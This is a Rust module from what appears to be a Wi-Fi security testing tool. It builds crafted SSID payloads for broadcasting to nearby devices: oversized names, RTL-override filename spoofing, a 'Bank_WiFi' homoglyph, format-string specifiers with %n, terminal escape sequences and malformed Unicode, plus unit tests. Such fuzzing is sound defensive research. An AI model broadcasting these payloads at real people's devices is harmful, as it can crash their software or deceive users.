//! Tier 1 SSID payload generator.
//!
//! Tier 1 attacks need no monitor-mode hardware: crafted SSID strings are
//! fed to a real AP stack (hostapd) which broadcasts them for real client
//! devices and their UIs to render. This module only produces the raw byte
//! payloads; [`crate::ie::InformationElement::Ssid`] or `pharos-hostapd`'s
//! config generator are responsible for getting them onto the air.
//!
//! Per 9.4.2.2, a spec-compliant SSID element is 0-32 octets. Everything
//! here that exceeds that is intentionally out of spec.

/// The maximum SSID length defined by 9.4.2.2.
pub const SPEC_MAX_SSID_LEN: usize = 32;

/// U+202E RIGHT-TO-LEFT OVERRIDE.
pub const RTL_OVERRIDE: char = '\u{202E}';
/// U+202D LEFT-TO-RIGHT OVERRIDE.
pub const LTR_OVERRIDE: char = '\u{202D}';
/// U+200D ZERO WIDTH JOINER.
pub const ZERO_WIDTH_JOINER: char = '\u{200D}';
/// U+200B ZERO WIDTH SPACE.
pub const ZERO_WIDTH_SPACE: char = '\u{200B}';
/// U+0301 COMBINING ACUTE ACCENT.
pub const COMBINING_ACUTE: char = '\u{0301}';

/// An SSID payload with a human-readable label, for enumeration in
/// campaigns and reports.
#[derive(Debug, Clone)]
pub struct SsidPayload {
    pub label: &'static str,
    pub bytes: Vec<u8>,
}

/// A byte string one longer than the spec maximum, repeating an ASCII filler.
pub fn oversized(len: usize) -> Vec<u8> {
    vec![b'A'; len]
}

/// Repeats `0x41` ('A') to `SPEC_MAX_SSID_LEN + 1` bytes: the smallest
/// possible spec violation.
pub fn just_over_spec_max() -> Vec<u8> {
    oversized(SPEC_MAX_SSID_LEN + 1)
}

/// 255 bytes: the largest length representable in a single (mismatched) IE
/// length octet.
pub fn max_ie_length() -> Vec<u8> {
    oversized(0xff)
}

/// Far beyond even a mismatched single-byte IE length field, to probe
/// buffer handling in config-file-driven (tier 1) paths that don't share
/// the raw-frame length ceiling.
pub fn grossly_oversized() -> Vec<u8> {
    oversized(4096)
}

/// A visible ASCII label followed by a Unicode RTL override, so renderers
/// that don't correctly scope bidi control characters show trailing text
/// (e.g. a spoofed file extension or trailing flag) reversed or relocated.
pub fn rtl_override() -> Vec<u8> {
    format!("Free_WiFi{RTL_OVERRIDE}gpj.exe").into_bytes()
}

/// LTR and RTL overrides interleaved, without matching pop-directional-
/// formatting characters, to probe UIs that don't correctly balance bidi
/// control runs.
pub fn bidi_bomb() -> Vec<u8> {
    let mut s = String::new();
    for _ in 0..8 {
        s.push(RTL_OVERRIDE);
        s.push_str("AB");
        s.push(LTR_OVERRIDE);
        s.push_str("CD");
    }
    s.into_bytes()
}

/// A base character followed by a long run of zero-width joiners, which can
/// cause naive text shapers to allocate unboundedly attempting to form a
/// single emoji-style grapheme cluster.
pub fn zero_width_joiner_chain(count: usize) -> Vec<u8> {
    let mut s = String::from("\u{1F468}"); // MAN, a common ZWJ-sequence base
    for _ in 0..count {
        s.push(ZERO_WIDTH_JOINER);
        s.push('\u{200D}');
    }
    s.into_bytes()
}

/// Zero-width spaces interspersed through a visible ASCII string, so it
/// visually resembles a shorter or different string while comparing unequal
/// byte-for-byte.
pub fn zero_width_space_homoglyph(visible: &str) -> Vec<u8> {
    let mut s = String::new();
    for c in visible.chars() {
        s.push(c);
        s.push(ZERO_WIDTH_SPACE);
    }
    s.into_bytes()
}

/// A base letter followed by many stacked combining marks, which can cause
/// pathological rendering time/height in naive text layout engines
/// ("zalgo").
pub fn combining_character_stack(count: usize) -> Vec<u8> {
    let mut s = String::from("e");
    for _ in 0..count {
        s.push(COMBINING_ACUTE);
    }
    s.into_bytes()
}

/// Raw NUL bytes embedded between visible ASCII segments, to probe C-string
/// (`strlen`/`strcpy`-style) truncation bugs in code that treats the SSID
/// as NUL-terminated despite 802.11 carrying an explicit length.
pub fn embedded_nulls() -> Vec<u8> {
    let mut v = b"visible".to_vec();
    v.push(0x00);
    v.extend_from_slice(b"hidden_after_nul");
    v
}

/// printf-style format specifiers, to probe any code path that
/// (incorrectly) passes the SSID as a format string rather than a literal.
pub fn format_string_specifiers() -> Vec<u8> {
    b"%n%n%n%s%s%s%x%x%x%p%p AAAA%n".to_vec()
}

/// Every C0 control character (0x00-0x1F) except NUL (see [`embedded_nulls`]
/// for that case specifically), plus DEL (0x7F).
pub fn control_characters() -> Vec<u8> {
    let mut v: Vec<u8> = (0x01..=0x1f).collect();
    v.push(0x7f);
    v
}

/// ANSI/VT100 escape sequences, for terminal-based tooling (e.g. `iwlist`,
/// logging pipelines) that prints SSIDs to a terminal without sanitizing them.
pub fn terminal_escape_sequences() -> Vec<u8> {
    let mut v = Vec::new();
    v.extend_from_slice(b"\x1b]0;pwned\x07"); // set window title
    v.extend_from_slice(b"\x1b[2J\x1b[H"); // clear screen, home cursor
    v.extend_from_slice(b"\x1b[31mred\x1b[0m");
    v
}

/// A mix of scripts with very different rendering widths/directions
/// (Latin, CJK, Arabic, Devanagari, emoji) concatenated, to probe
/// mixed-script rendering and any script-based confusable-detection logic.
pub fn mixed_scripts() -> Vec<u8> {
    "Wifi\u{4E2D}\u{6587}\u{0627}\u{0644}\u{0639}\u{0631}\u{0628}\u{064A}\u{0629}\u{0939}\u{093F}\u{0928}\u{094D}\u{0926}\u{0940}\u{1F4F6}"
        .to_string()
        .into_bytes()
}

/// Invalid UTF-8 byte sequences (lone continuation bytes, overlong
/// encodings, bytes that are never valid in any UTF-8 position) wrapped in
/// otherwise-visible ASCII, to probe non-UTF-8-safe string handling.
pub fn invalid_utf8() -> Vec<u8> {
    let mut v = b"bad-utf8-".to_vec();
    v.extend_from_slice(&[0xff, 0xfe, 0x80, 0x80, 0xc0, 0xc1]);
    v
}

/// Every named payload in this module, labeled for use in reports and
/// campaign enumeration.
pub fn all_tier1_payloads() -> Vec<SsidPayload> {
    vec![
        SsidPayload { label: "just_over_spec_max", bytes: just_over_spec_max() },
        SsidPayload { label: "max_ie_length", bytes: max_ie_length() },
        SsidPayload { label: "grossly_oversized", bytes: grossly_oversized() },
        SsidPayload { label: "rtl_override", bytes: rtl_override() },
        SsidPayload { label: "bidi_bomb", bytes: bidi_bomb() },
        SsidPayload { label: "zero_width_joiner_chain", bytes: zero_width_joiner_chain(64) },
        SsidPayload { label: "zero_width_space_homoglyph", bytes: zero_width_space_homoglyph("Bank_WiFi") },
        SsidPayload { label: "combining_character_stack", bytes: combining_character_stack(128) },
        SsidPayload { label: "embedded_nulls", bytes: embedded_nulls() },
        SsidPayload { label: "format_string_specifiers", bytes: format_string_specifiers() },
        SsidPayload { label: "control_characters", bytes: control_characters() },
        SsidPayload { label: "terminal_escape_sequences", bytes: terminal_escape_sequences() },
        SsidPayload { label: "mixed_scripts", bytes: mixed_scripts() },
        SsidPayload { label: "invalid_utf8", bytes: invalid_utf8() },
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn just_over_spec_max_is_one_byte_over() {
        assert_eq!(just_over_spec_max().len(), SPEC_MAX_SSID_LEN + 1);
    }

    #[test]
    fn max_ie_length_is_255_bytes() {
        assert_eq!(max_ie_length().len(), 255);
    }

    #[test]
    fn rtl_override_contains_the_override_codepoint() {
        let bytes = rtl_override();
        let s = String::from_utf8(bytes).unwrap();
        assert!(s.contains(RTL_OVERRIDE));
    }

    #[test]
    fn embedded_nulls_has_content_after_the_nul() {
        let bytes = embedded_nulls();
        let nul_pos = bytes.iter().position(|&b| b == 0).unwrap();
        assert!(nul_pos < bytes.len() - 1, "expected bytes after the embedded NUL");
    }

    #[test]
    fn format_string_specifiers_contains_percent_n() {
        let bytes = format_string_specifiers();
        assert!(bytes.windows(2).any(|w| w == b"%n"));
    }

    #[test]
    fn control_characters_excludes_nul_and_includes_del() {
        let bytes = control_characters();
        assert!(!bytes.contains(&0x00));
        assert!(bytes.contains(&0x7f));
    }

    #[test]
    fn invalid_utf8_is_not_valid_utf8() {
        let bytes = invalid_utf8();
        assert!(std::str::from_utf8(&bytes).is_err());
    }

    #[test]
    fn all_tier1_payloads_are_nonempty_and_labeled() {
        let payloads = all_tier1_payloads();
        assert!(!payloads.is_empty());
        for p in &payloads {
            assert!(!p.label.is_empty());
            assert!(!p.bytes.is_empty());
        }
    }

    #[test]
    fn zero_width_joiner_chain_scales_with_count() {
        let short = zero_width_joiner_chain(1);
        let long = zero_width_joiner_chain(10);
        assert!(long.len() > short.len());
    }
}
